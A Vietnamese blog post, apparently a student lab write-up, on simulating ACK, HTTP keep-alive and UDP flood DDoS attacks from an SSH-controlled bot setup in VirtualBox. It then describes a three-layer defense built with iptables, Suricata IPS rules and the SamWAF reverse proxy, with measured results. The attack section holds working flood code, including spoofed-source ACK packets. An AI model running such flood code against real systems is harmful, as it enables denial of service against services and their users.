---
title: "Mô phỏng tấn công DDoS và phòng chống"
date: 2026-12-26T21:35:00+07:00
categories: ["KMA Projects"]
tags: ["DDoS", "Blue Team", "SOC", "iptables", "Suricata", "SamWAF"]
cover: "images/posts_cover/ddos-cover.webp"
banner: "images/posts_cover/ddos-cover.webp"
description: "Hướng dẫn dựng lab mô phỏng tấn công DDoS đa phương thức (ACK Flood, HTTP Keep-Alive Flood, UDP Flood) trên VirtualBox và triển khai kiến trúc phòng thủ 3 lớp nối tiếp bằng iptables, Suricata IPS và SamWAF."
---

> **Lưu ý phạm vi thực hành:** Toàn bộ bài lab dưới đây được triển khai và kiểm thử trong mạng ảo hóa cô lập (`10.0.2.0/24` trên VirtualBox) phục vụ mục đích học tập, nghiên cứu phòng thủ **Blue Team / SOC**. Không áp dụng mã mô phỏng tấn công lên bất kỳ hệ thống nào ngoài phạm vi được phép.

Khi nói đến phòng chống DDoS trên Linux, rất nhiều người mới chỉ dừng ở việc chặn vài dòng `iptables` cơ bản. Thực tế khi kẻ tấn công kết hợp nhiều tầng cùng lúc — vừa xả gói giả IP ở tầng 3/4, vừa mở kết nối **HTTP Keep-Alive** ở tầng 7 — một lớp tường lửa đơn lẻ sẽ rất nhanh bộc lộ điểm yếu.

Trong bài viết này, mình chia sẻ lại toàn bộ quy trình dựng bài lab **Mô phỏng tấn công DDoS và phòng chống 3 lớp** (Bài tập lớn tại KMA) theo hướng dễ theo dõi để bạn có thể tự dựng lại trên máy cá nhân, tự bắn thử 3 hướng tấn công và quan sát trực tiếp hiệu quả chặn lọc trên Wireshark, `nload` và `htop`.

---

## 1. Dựng mô hình lab 4 máy ảo

Để mô phỏng đúng bản chất **phân tán** (nhiều nguồn tấn công cùng lúc) mà vẫn gọn nhẹ trên một máy tính cá nhân, bài lab dùng **4 máy ảo trên VirtualBox** nối chung vào 1 mạng **NAT Network** dải `10.0.2.0/24`:

![Sơ đồ mô hình mạng thực nghiệm 4 máy ảo và luồng phòng thủ 3 lớp](images/01-topology.webp)

| Máy ảo | Hệ điều hành | IP / Card mạng | Tài khoản lab | Vai trò & Công cụ chính |
| :--- | :--- | :--- | :--- | :--- |
| **Controller** | Kali Linux | `10.0.2.4` (`enp0s3`) | `kali` | Chạy `attack.py` điều khiển 2 bot qua SSH (`paramiko`), kiểm tra web bằng `curl` |
| **Bot 1** | Ubuntu Linux | `10.0.2.3` (`enp0s3`) | `user1` | Nhận script `a.py` từ Kali qua SSH, phát lưu lượng ACK / HTTP / UDP |
| **Bot 2** | Ubuntu Linux | `10.0.2.5` (`enp0s3`) | `user2` | Chạy song song với Bot 1 để tạo lưu lượng phân tán |
| **Victim Server** | Ubuntu Server | `10.0.2.15` (`enp0s3`) | `katori` | Chạy **Apache 2**, `defense.py` (iptables + Suricata IPS + SamWAF), `Wireshark`, `nload`, `htop` |

### Chuẩn bị nhanh môi trường trước khi chạy
- **Trên 2 máy Bot (`10.0.2.3`, `10.0.2.5`)**: Bật `openssh-server` để máy Kali điều phối được qua SSH; đảm bảo user có quyền `sudo`.
- **Trên máy Kali (`10.0.2.4`)**: Cài thư viện `paramiko` (`pip install paramiko` hoặc `sudo apt install python3-paramiko`) để chạy `attack.py`.
- **Trên máy đích Ubuntu Server (`10.0.2.15`)**:
  ```bash
  sudo apt update
  sudo apt install -y apache2 iptables suricata wireshark nload htop curl
  ```
  Kiểm tra máy Kali truy cập được web mặc định của nạn nhân bằng `curl -I http://10.0.2.15/` trả về `HTTP/1.1 200 OK`.

---

## 2. Cơ chế kịch bản tấn công (`attack.py`)

File `attack.py` chạy trên Kali Linux đóng vai trò bộ điều phối (C2 đơn giản). Khi bạn chọn 1 hoặc nhiều hướng tấn công trong menu, nó kết nối SSH vào cả 2 máy Bot, tự sinh file `a.py` chứa đúng các vector đã chọn rồi thực thi đồng loạt. Khi bạn bấm `Ctrl + C`, chương trình sẽ tự gửi lệnh `pkill -9 -f 'a.py'` để dừng sạch cả 2 bot.

Ba vector tấn công được thiết kế để đánh vào **3 điểm yếu hoàn toàn khác nhau**:

1. **ACK Flood (`ack_worker`)**:
   - Dùng `Scapy` chạy đa tiến trình theo toàn bộ số nhân CPU.
   - Giả mạo IP nguồn ngẫu nhiên (`RandIP()`), bật cờ `TCP ACK` dù chưa hề bắt tay 3 bước, kèm payload lớn (`b"LOL" * 1818`, tổng gói `5.494 byte > MTU 1.500 byte`).
   - **Tác động**: Gây phân mảnh IP và ép nhân Linux trên máy đích phải trả về hàng loạt gói **`TCP RST`**, tiêu hao CPU xử lý ngắt mạng.
2. **HTTP Keep-Alive Flood (`http_worker`)**:
   - Mỗi bot chạy `ThreadPoolExecutor(max_workers=50)` (2 bot = **100 luồng**), dùng `requests.Session()` giữ kết nối **HTTP Keep-Alive** để gửi lặp `GET /` liên tục từ IP thật vào cổng `80`.
   - **Điểm hiểm hóc**: Nếu chỉ giới hạn tốc độ mở kết nối mới (`ctstate NEW`) ở `iptables` tầng 4, kẻ tấn công chỉ cần bắt tay 1 lần rồi xả hàng trăm request `GET /` ngay trong phiên `ESTABLISHED` đó — tường lửa tầng 4 thông thường sẽ bó tay.
3. **UDP Flood (`udpflood`)**:
   - Dùng socket UDP gửi liên tục payload `1.818 byte` (tổng khung `1.846 byte > MTU`) vào cổng `80` (cổng vốn chạy TCP, không mở UDP).
   - **Tác động**: Máy đích buộc phải trả ngược hàng loạt gói **`ICMP Port Unreachable`**, đồng thời làm phình bảng theo dõi trạng thái `conntrack` nếu không xử lý sớm ở bảng `raw`.

Trích lõi tạo tải của 3 vector trong `attack.py`:

```python
# 1. ACK Flood (giả IP + gói lớn > MTU)
def ack_worker():
    pkt = IP(src=RandIP(), dst=TARGET) / TCP(sport=RandShort(), dport=PORT, flags="A") / Raw(b"LOL" * 1818)
    send(pkt, loop=1, verbose=0)

# 2. HTTP Keep-Alive Flood (50 luồng/bot giữ phiên requests.Session)
def http_worker():
    session = requests.Session()
    while True:
        try:
            session.get(URL, timeout=2)
        except Exception:
            pass

# 3. UDP Flood (gửi thẳng vào cổng 80)
def udpflood():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b"c" * 1818
    while True:
        try:
            sock.sendto(payload, (TARGET, PORT))
        except Exception:
            pass
```

---

## 3. Thiết kế kiến trúc phòng thủ 3 lớp (`defense.py`)

Thay vì dồn tất cả gánh nặng cho một công cụ, `defense.py` xây dựng **đường ống phòng thủ 3 lớp nối tiếp** trên Ubuntu Server (`10.0.2.15`). Nguyên tắc cốt lõi là **lọc rẻ trước, lọc sâu sau**:

```text
Lưu lượng vào card enp0s3 (10.0.2.15)
   │
   ▼
[Lớp 1: Firewall L3/L4 tại nhân Linux — sysctl + iptables]
   ├─ raw PREROUTING : UDP/80 -> CT --notrack (miễn tạo phiên conntrack)
   ├─ sysctl         : nf_conntrack_tcp_loose=0, tcp_syncookies=1, conntrack_max=262144
   ├─ Luôn mở        : lo (127.0.0.1), SSH (22), giao diện SamWAF (26666)
   └─ Chuỗi DDOS_L3_L4:
        ├─ ACK INVALID  -> DROP (cắt đứt TCP RST chiều ra)
        ├─ UDP/80       -> DROP (cắt đứt ICMP Port Unreachable)
        ├─ SYN > 15/IP  -> DROP (connlimit)
        └─ NEW <= 10/s (burst 20) -> -j RETURN (chuyển tiếp sang Lớp 2)
   │
   ▼
[Lớp 2: Suricata IPS Inline — chuỗi DDOS_IPS -> NFQUEUE 0]
   ├─ Chặn 2 chiều (INPUT dport 80 & OUTPUT sport 80) kèm --queue-bypass
   └─ 3 luật drop gọn: HTTP GET > 25/5s (sid:1000001), UDP/80 (1000002), ACK (1000003)
   │
   ▼
[Lớp 3: SamWAF L7 Reverse Proxy (:80 -> Apache 127.0.0.1:8080)]
   ├─ Tự động chuyển Apache sang 127.0.0.1:8080, SamWAF đứng cổng 80
   ├─ Luật Anti-CC (LAB_HTTP_FLOOD_BAN): vượt 25 + 10 = 35 req/5s -> khóa IP 300 giây
   └─ Bật sẵn bộ lọc OWASP (Bot, SQLi, XSS, Scan, RCE, Traversal...)
   │
   ▼
[Apache Web Server 127.0.0.1:8080] -> Trả HTTP 200 OK cho người dùng hợp lệ
```

### 4 chi tiết kỹ thuật quan trọng khi tự triển khai

Nếu bạn tự gõ rule thay vì chạy script `defense.py`, hãy đặc biệt chú ý 4 điểm sau — đây là các lỗi dễ gặp nhất khi làm lab DDoS trên Linux:

1. **Tại sao phải đặt `net.netfilter.nf_conntrack_tcp_loose=0`?**  
   Mặc định Linux để `tcp_loose=1`, cho phép nhận gói TCP giữa chừng (như gói ACK lạc phiên) và tự dựng trạng thái mới. Đặt về `0` sẽ ép mọi gói ACK không có bắt tay 3 bước chuyển thành `INVALID`, giúp rule `iptables` hủy sạch ngay tại nhân mà không phát ngược gói `TCP RST`.
2. **Tại sao `hashlimit` phải dùng `-j RETURN` chứ không dùng `-j ACCEPT`?**  
   Nếu dùng `-j ACCEPT`, gói tin sẽ thoát hẳn khỏi chuỗi `INPUT` và **nhảy cóc qua lớp `DDOS_IPS` (Suricata)** phía sau. Dùng `-j RETURN` chỉ thoát khỏi chuỗi con `DDOS_L3_L4` để gói tin đi tiếp xuống `DDOS_IPS`.
3. **Tại sao phải gắn `NFQUEUE` ở cả `INPUT --dport 80` lẫn `OUTPUT --sport 80`?**  
   Suricata IPS cần nhìn thấy **cả hai chiều** của luồng TCP để xác nhận trạng thái `flow:established` và phân tích chính xác tầng HTTP (`http.method; content:"GET"`). Đồng thời cờ `--queue-bypass` đảm bảo nếu bạn tắt dịch vụ Suricata thì cổng `80` không bị treo cứng.
4. **Tại sao cần `iptables -t raw -A PREROUTING -p udp --dport 80 -j CT --notrack`?**  
   Bảng `raw` chạy **trước** `conntrack`. Nếu chỉ `DROP` UDP ở bảng `filter`, nhân Linux vẫn mất công tạo bản ghi `conntrack` cho từng gói rác rồi mới hủy. Gắn `--notrack` ở `raw` giúp bảo vệ hoàn toàn bảng `conntrack` khi chịu lũ UDP.

### Bộ cấu hình chuẩn có thể chạy tay (nếu muốn kiểm chứng từng phần)

**1. Chuỗi lệnh `sysctl` & `iptables` khi bật đủ 3 lớp:**

```bash
# Cứng hóa nhân Linux
sudo modprobe nf_conntrack nfnetlink_queue
sudo sysctl -w net.netfilter.nf_conntrack_tcp_loose=0
sudo sysctl -w net.ipv4.tcp_syncookies=1
sudo sysctl -w net.ipv4.tcp_max_syn_backlog=4096
sudo sysctl -w net.ipv4.tcp_synack_retries=2
sudo sysctl -w net.netfilter.nf_conntrack_max=262144

# Miễn theo dõi conntrack cho UDP cổng 80
sudo iptables -t raw -A PREROUTING -p udp --dport 80 -j CT --notrack

# Luôn giữ thông suốt loopback, SSH và cổng quản trị SamWAF
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 26666 -j ACCEPT
sudo iptables -A OUTPUT -o lo -j ACCEPT
sudo iptables -A OUTPUT -p tcp --sport 22 -j ACCEPT
sudo iptables -A OUTPUT -p tcp --sport 26666 -j ACCEPT

# Lớp 1: Firewall L3/L4 (DDOS_L3_L4)
sudo iptables -N DDOS_L3_L4
sudo iptables -A INPUT -j DDOS_L3_L4
sudo iptables -A DDOS_L3_L4 -p tcp --tcp-flags ACK ACK -m conntrack --ctstate INVALID -j DROP
sudo iptables -A DDOS_L3_L4 -p udp --dport 80 -j DROP
sudo iptables -A DDOS_L3_L4 -p tcp --syn --dport 80 -m connlimit --connlimit-above 15 --connlimit-mask 32 -j DROP
sudo iptables -A DDOS_L3_L4 -p tcp --dport 80 -m conntrack --ctstate NEW \
  -m hashlimit --hashlimit-name http_conn_rate --hashlimit-mode srcip \
  --hashlimit-upto 10/second --hashlimit-burst 20 --hashlimit-htable-expire 60000 -j RETURN
sudo iptables -A DDOS_L3_L4 -p tcp --dport 80 -m conntrack --ctstate NEW -j DROP

# Lớp 2: Đẩy lưu lượng sạch cổng 80 sang Suricata IPS (NFQUEUE 0)
sudo iptables -N DDOS_IPS
sudo iptables -A DDOS_IPS -p tcp --dport 80 -j NFQUEUE --queue-num 0 --queue-bypass
sudo iptables -A DDOS_IPS -p udp --dport 80 -j NFQUEUE --queue-num 0 --queue-bypass
sudo iptables -A INPUT -j DDOS_IPS
sudo iptables -A OUTPUT -p tcp --sport 80 -j NFQUEUE --queue-num 0 --queue-bypass

sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
```

**2. Ba luật `drop` của Suricata IPS (`/etc/suricata/rules/local.rules`):**

```text
drop http any any -> 10.0.2.15 80 (msg:"IPS DROP HTTP GET Flood"; flow:established,to_server; http.method; content:"GET"; detection_filter:track by_src,count 25,seconds 5; classtype:attempted-dos; priority:1; sid:1000001; rev:2;)
drop udp any any -> 10.0.2.15 80 (msg:"IPS DROP UDP Flood to Web Port"; detection_filter:track by_src,count 20,seconds 5; classtype:attempted-dos; priority:1; sid:1000002; rev:2;)
drop tcp any any -> 10.0.2.15 80 (msg:"IPS DROP TCP ACK Flood"; flow:not_established,to_server; flags:A; detection_filter:track by_src,count 20,seconds 5; classtype:attempted-dos; priority:1; sid:1000003; rev:2;)
```

Khởi chạy Suricata ở chế độ IPS nội tuyến:
```bash
sudo suricata -D -c /etc/suricata/suricata.yaml -l /var/log/suricata -q 0 -S /etc/suricata/rules/local.rules
tail -n 20 -F /var/log/suricata/fast.log
```

**3. Lớp 3 — SamWAF (tự động hóa qua `defense.py`):**  
`defense.py` tự tải và cài SamWAF vào `/opt/SamWaf`, đổi cấu hình Apache (`/etc/apache2/ports.conf` và `000-default.conf`) sang lắng nghe nội bộ `127.0.0.1:8080`, cấu hình SamWAF đứng ở `:80` làm reverse proxy và gọi API nội bộ nạp luật Anti-CC (`window_sec: 5`, `threshold: 25`, `burst: 10`, vượt 35 request/5s sẽ **ban IP 300 giây**).

---

## 4. Hướng dẫn chạy thực nghiệm 4 kịch bản & kiểm chứng

> **Mẹo thực nghiệm sạch:** Trước mỗi kịch bản, chạy `sudo python3 defense.py reset` (hoặc chọn mục `8. Reset rules` trong menu) để đưa `iptables`, `sysctl`, Suricata và Apache về trạng thái nền. Luôn mở sẵn Wireshark bắt gói trên `enp0s3` cùng 1 cửa sổ `nload enp0s3` và `htop` trên Ubuntu Server.

### Kịch bản 1: Tấn công và phòng chống ACK Flood

1. **Phát động tấn công**: Trên Kali chạy `python3 attack.py`, chọn `1` vector → chọn `1` (**ACK flood**).

![Kali Linux phát động tấn công ACK flood](images/02-ack-attack.webp)

2. **Xác nhận trước khi phòng thủ**: Mở Wireshark lọc `tcp.flags.ack == 1 && tcp.flags.syn == 0`. Bạn sẽ thấy dày đặc gói ACK từ đủ loại IP giả kèm chuỗi gói lỗi **`TCP RST`** bắn ngược ra từ `10.0.2.15`.

![Wireshark ghi nhận lũ gói ACK và chuỗi phản hồi TCP RST trước khi bật phòng thủ](images/03-ack-ws-before.webp)

3. **Kích hoạt phòng thủ**: Khi 2 bot vẫn đang chạy, trên Ubuntu Server chạy `sudo python3 defense.py` và chọn mục **`1` (`ACK flood`)** để bật `nf_conntrack_tcp_loose=0` cùng luật `DROP` gói `ACK INVALID` trong `DDOS_L3_L4`.

![Ubuntu Server bật chế độ 1 lọc ACK flood trên defense.py](images/04-ack-defense.webp)

4. **Kiểm chứng kết quả**: Quan sát lại Wireshark — toàn bộ gói phản hồi **`TCP RST` biến mất hoàn toàn**, lưu lượng Outgoing trên `nload` tụt từ `36,22 kBit/s` về `0,00 Bit/s`, tải CPU lõi 0 giảm mạnh từ `40,0%` xuống `16,9%`.

![Wireshark sau khi bật chế độ 1 hết hẳn gói TCP RST](images/05-ack-ws-after.webp)

---

### Kịch bản 2: Tấn công và phòng chống HTTP Keep-Alive Flood

1. **Phát động tấn công**: Reset lab, sau đó trên Kali chạy `python3 attack.py` → `1` → `2` (**HTTP flood**). Cả 2 bot mở 100 luồng `Keep-Alive` xả yêu cầu `GET /` liên tục vào cổng `80`.

![Kali Linux phát động tấn công HTTP Keep-Alive flood](images/06-http-attack.webp)

2. **Xác nhận trước khi phòng thủ**: Lọc `http.request` trên Wireshark thấy hàng loạt gói `GET /` đổ dồn từ `10.0.2.3` và `10.0.2.5`, băng thông chiều ra (`nload Outgoing`) vọt lên **`5,84 MBit/s`** do Apache phải liên tục trả trang web.

![Wireshark ghi nhận lưu lượng HTTP Keep-Alive flood từ 2 bot](images/07-http-ws-before.webp)

3. **Kích hoạt phòng thủ 3 lớp**: Chọn mục **`2` (`HTTP flood`)** trên `defense.py`. Script tự động bật nối tiếp **Lớp 1** (`connlimit` + `hashlimit -j RETURN`) → **Lớp 2** (Suricata IPS `sid:1000001`) → **Lớp 3** (SamWAF Anti-CC khóa IP 300s).

![Ubuntu Server bật chế độ 2 kích hoạt phòng thủ 3 lớp cho HTTP flood](images/08-http-defense.webp)

4. **Kiểm chứng kết quả**: Luồng HTTP Keep-Alive từ 2 bot bị cắt đứt triệt để; băng thông Outgoing rơi từ `5,84 MBit/s` xuống **`0,00 Bit/s`**, CPU lõi 0 hạ từ `45,9%` xuống chỉ còn **`10,6%`**, trong khi client hợp lệ vẫn nhận phản hồi bình thường.

![Kết quả kiểm chứng Wireshark sau khi bật phòng thủ HTTP flood 3 lớp](images/09-http-ws-after.webp)

---

### Kịch bản 3: Tấn công và phòng chống UDP Flood

1. **Phát động tấn công**: Reset lab, trên Kali chạy `python3 attack.py` → `1` → `3` (**UDP flood**).

![Kali Linux phát động tấn công UDP flood](images/10-udp-attack.webp)

2. **Xác nhận trước khi phòng thủ**: Lọc `udp.port == 80 || icmp` trên Wireshark sẽ thấy dày đặc gói UDP phân mảnh đi kèm hàng loạt gói phản hồi **`ICMP Destination Unreachable (Port Unreachable)`** từ `10.0.2.15`.

![Wireshark ghi nhận UDP flood và phản hồi ICMP Port Unreachable trước khi phòng thủ](images/11-udp-ws-before.webp)

3. **Kích hoạt phòng thủ**: Chọn mục **`3` (`UDP flood`)** trên `defense.py` để áp dụng `CT --notrack` ở bảng `raw PREROUTING` và hủy `UDP/80` ngay tại `DDOS_L3_L4` (không ảnh hưởng DNS cổng `53`).

![Ubuntu Server bật chế độ 3 lọc UDP flood trên defense.py](images/12-udp-defense.webp)

4. **Kiểm chứng kết quả**: Gói phản hồi `ICMP Port Unreachable` dừng hẳn trên Wireshark, lưu lượng chiều ra về `0,00 Bit/s` và tải CPU giảm rõ rệt từ `50,8% / 31,8%` xuống `31,2% / 7,9%`.

![Wireshark sau khi bật chế độ 3 không còn phản hồi ICMP Port Unreachable](images/13-udp-ws-after.webp)

---

### Kịch bản 4: Tấn công đa phương thức đồng thời (ACK + HTTP + UDP)

Đây là bài kiểm tra nặng nhất để xem các lớp phòng thủ có xung đột nhau hay không khi cả 3 hướng đánh vào cùng một lúc.

1. **Phát động tổng lực**: Trên Kali chạy `python3 attack.py`, chọn `3` vectors → nhập lần lượt `1`, `2`, `3`.

![Kali Linux phát động đồng thời cả 3 phương thức ACK, HTTP và UDP flood](images/14-multi-attack.webp)

2. **Xác nhận trước khi phòng thủ**: Wireshark hiển thị hỗn hợp dày đặc gồm gói ACK + `TCP RST`, yêu cầu HTTP `GET /`, và gói UDP + `ICMP Port Unreachable`; CPU nhảy lên **`56,0% / 46,7%`** và băng thông chiều ra đạt **`5,27 MBit/s`**.

![Wireshark trước khi bật phòng thủ khi bị tấn công đa phương thức](images/15-multi-ws-before.webp)

3. **Kích hoạt phòng thủ đa phương thức**: Chọn mục **`4` (`Multi-vector`)** → **`2` (`All 3 vectors`)** trên `defense.py`. Toàn bộ pipeline **L1 (`DDOS_L3_L4`) → L2 (`Suricata IPS`) → L3 (`SamWAF`)** hoạt động đồng thời mà không xung đột rule.

![Ubuntu Server kích hoạt chế độ 4 phòng thủ đa phương thức 3 lớp](images/16-multi-defense.webp)

4. **Kiểm chứng kết quả**: Toàn bộ gói phản hồi rác (`TCP RST`, `ICMP Port Unreachable`) và luồng trả HTTP cho bot bị triệt tiêu hoàn toàn (`Outgoing: 0,00 Bit/s`), tải CPU giảm mạnh còn **`22,5% / 5,3%`**, cổng quản trị SSH (`22`) và SamWAF (`26666`) vẫn hoạt động mượt mà.

![Wireshark sau khi bật phòng thủ đa phương thức 3 lớp](images/17-multi-ws-after.webp)

---

## 5. Tổng hợp số liệu đo đạc thực nghiệm

Bảng dưới đây ghi lại toàn bộ chỉ số `nload` (băng thông mạng) và `htop` (CPU / RAM) đo trực tiếp trên Ubuntu Server (`10.0.2.15`) ở hai thời điểm **Trước** và **Sau** khi kích hoạt `defense.py` (trong khi 2 máy bot vẫn duy trì cường độ tấn công):

| Kịch bản thực nghiệm | `nload` Incoming (Trước → Sau) | `nload` Outgoing (Trước → Sau) | `htop` CPU lõi 0 / lõi 1 (Trước → Sau) | `htop` RAM (Trước → Sau) |
| :--- | :---: | :---: | :---: | :---: |
| **Trạng thái nền (sau Reset)** | `0,00 Bit/s` | `0,00 Bit/s` | `2,8% / 1,3%` | `0,96 / 3,82 GB` |
| **ACK Flood đơn phương thức** | `3,64 → 3,59 MBit/s` | `36,22 kBit/s → 0,00 Bit/s` | `40,0% / 28,9% → 16,9% / 8,9%` | `1,15 → 1,19 GB` |
| **HTTP Keep-Alive Flood** | `459,70 → 87,18 kBit/s` | `5,84 MBit/s → 0,00 Bit/s` | `45,9% / 33,9% → 10,6% / 3,5%` | `1,04 → 1,18 GB` |
| **UDP Flood đơn phương thức** | `7,30 → 9,54 MBit/s` | `9,13–14,59 kBit/s → 0,00 Bit/s` | `50,8% / 31,8% → 31,2% / 7,9%` | `1,06 → 1,12 GB` |
| **Đa phương thức (cả 3 vector)** | `0,95 → 4,12–5,89 MBit/s` | `5,27 MBit/s → 0,00 Bit/s` | `56,0% / 46,7% → 22,5% / 5,3%` | `1,05 → 1,23 GB` |

### Rút ra từ kết quả đo
- **Chiều ra (`Outgoing`) về `0,00 Bit/s` ở cả 4 kịch bản**: chứng minh máy chủ không còn bị ép phản hồi `TCP RST`, `ICMP Port Unreachable` hay phục vụ hàng trăm luồng HTTP độc hại.
- **CPU giảm sâu (từ `40%–56%` xuống còn `10,6%–31,2%`)**: nhờ tầng `iptables + sysctl` gánh toàn bộ lưu lượng rác tầng thấp trước, giữ cho Suricata IPS và SamWAF tầng 7 không bị ngộp.
- **Giới hạn cần biết khi đem ra môi trường thực tế**: Vì cả 3 lớp lọc đều đặt trên chính máy chủ đích nên lưu lượng `Incoming` vẫn đi tới card mạng máy chủ. Trong hệ thống thật, nếu băng thông tấn công vượt dung lượng đường truyền từ nhà mạng (volumetric DDoS), cần kết hợp thêm lớp làm sạch ở biên mạng / upstream như **Cloudflare**, **Anycast Scrubbing Center** hoặc **BGP Flowspec**.
